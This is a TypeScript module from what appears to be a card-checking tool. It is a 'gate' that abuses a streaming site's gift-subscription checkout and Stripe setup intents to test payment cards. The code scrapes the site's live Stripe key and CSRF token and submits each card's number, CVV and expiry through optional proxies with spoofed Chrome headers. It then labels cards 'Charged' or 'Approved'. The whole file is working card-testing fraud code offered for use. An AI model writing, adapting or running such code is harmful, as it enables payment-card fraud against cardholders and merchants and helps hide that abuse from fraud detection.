import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/stripe/responses";

const origin = "https://watch.2ndtry.tv";
const checkoutPath = "/checkout/subscribe/gift?plan=monthly";
const checkoutUrl = `${origin}${checkoutPath}`;
const stripeVersion = "2026-03-25.dahlia";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const buyerEmail = "darkcheck@indigobook.com";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function stripeHeaders(): Record<string, string> {
  return {
    accept: "application/json",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/x-www-form-urlencoded",
    origin: "https://js.stripe.com",
    pragma: "no-cache",
    referer: "https://js.stripe.com/",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "user-agent": userAgent,
  };
}

export const gate: GateModule = {
  command: "s3t",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      return nativeFetch(input, { ...init, proxy: proxyUrl } as RequestInit & { proxy: string });
    };

    try {
      const pageResponse = await proxiedFetch(checkoutUrl, {
        headers: {
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "accept-language": "en-US,en;q=0.9",
          "user-agent": userAgent,
        },
        redirect: "follow",
      });
      mergeCookies(jar, pageResponse.headers);
      const pageHtml = await pageResponse.text();
      if (pageResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const csrfToken =
        pageHtml.match(/<meta[^>]+name=["']csrf-token["'][^>]+content=["']([^"']+)["']/i)?.[1] ?? "";
      const publishableKey = pageHtml.match(/pk_live_[A-Za-z0-9]+/)?.[0] ?? "";
      if (!publishableKey) {
        return responses.error("Stripe key not found");
      }

      const setupResponse = await proxiedFetch(`${origin}/checkout_setup_intent`, {
        method: "POST",
        headers: {
          accept: "*/*",
          "accept-language": "en-US,en;q=0.9",
          "cache-control": "no-cache",
          "content-type": "application/json",
          cookie: cookieHeader(jar),
          origin,
          pragma: "no-cache",
          referer: checkoutUrl,
          "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
          "sec-ch-ua-mobile": "?0",
          "sec-ch-ua-platform": '"Windows"',
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-origin",
          "user-agent": userAgent,
          "x-csrf-token": csrfToken,
          "x-requested-with": "XMLHttpRequest",
        },
        body: JSON.stringify({
          buyer_email: buyerEmail,
          gift_checkout: true,
          reauthenticate: false,
        }),
      });
      mergeCookies(jar, setupResponse.headers);
      const setupText = await setupResponse.text();
      let setupPayload: unknown;
      try {
        setupPayload = JSON.parse(setupText) as unknown;
      } catch {
        return responses.error("Invalid setup intent response");
      }
      if (setupResponse.status >= 400) {
        return classifyPayload(setupPayload);
      }

      const setupRecord =
        setupPayload && typeof setupPayload === "object"
          ? (setupPayload as Record<string, unknown>)
          : {};
      const clientSecret =
        typeof setupRecord.client_secret === "string" ? setupRecord.client_secret : "";
      const stripeAccount =
        typeof setupRecord.stripe_account_id === "string" ? setupRecord.stripe_account_id : "";
      const setupIntentId = clientSecret.split("_secret_")[0];
      if (!clientSecret || !setupIntentId) {
        return responses.error("Setup intent missing");
      }

      const confirmForm = new URLSearchParams();
      confirmForm.set("return_url", checkoutUrl);
      confirmForm.set("payment_method_data[billing_details][address][country]", "IN");
      confirmForm.set("payment_method_data[billing_details][address][postal_code]", "");
      confirmForm.set("payment_method_data[type]", "card");
      confirmForm.set("payment_method_data[card][number]", card.number);
      confirmForm.set("payment_method_data[card][cvc]", card.cvv);
      confirmForm.set("payment_method_data[card][exp_year]", String(card.year).slice(-2));
      confirmForm.set("payment_method_data[card][exp_month]", String(card.month).padStart(2, "0"));
      confirmForm.set("payment_method_data[allow_redisplay]", "unspecified");
      confirmForm.set("payment_method_data[referrer]", origin);
      confirmForm.set("expected_payment_method_type", "card");
      confirmForm.set("use_stripe_sdk", "true");
      confirmForm.set("key", publishableKey);
      if (stripeAccount) {
        confirmForm.set("_stripe_account", stripeAccount);
      }
      confirmForm.set("_stripe_version", stripeVersion);
      confirmForm.set("client_secret", clientSecret);

      const confirmResponse = await proxiedFetch(
        `https://api.stripe.com/v1/setup_intents/${setupIntentId}/confirm`,
        {
          method: "POST",
          headers: stripeHeaders(),
          body: confirmForm.toString(),
        },
      );
      const confirmText = await confirmResponse.text();
      let confirmPayload: unknown;
      try {
        confirmPayload = JSON.parse(confirmText) as unknown;
      } catch {
        return responses.error("Invalid payment response");
      }

      const confirmRecord =
        confirmPayload && typeof confirmPayload === "object"
          ? (confirmPayload as Record<string, unknown>)
          : {};
      const status = typeof confirmRecord.status === "string" ? confirmRecord.status : "";

      if (confirmResponse.status === 200) {
        if (status === "succeeded") {
          return responses.charged("Charged $3.20");
        }
        if (status === "requires_action" || status === "requires_confirmation") {
          return responses.approved("Authentication Required");
        }
        return classifyPayload(confirmPayload);
      }

      return classifyPayload(confirmPayload);
    } catch (error) {
      const message = error instanceof Error ? error.message : "";
      if (/PROXY|TUNNEL|ETIMEDOUT|ECONNRESET|ENOTFOUND|EAI_AGAIN|socket|fetch failed/i.test(message)) {
        return responses.error(`PROXY_ERROR ${message}`);
      }
      if (/timeout/i.test(message)) {
        return responses.error("REQUEST TIMEOUT");
      }
      return responses.error("Gate request failed");
    }
  },
};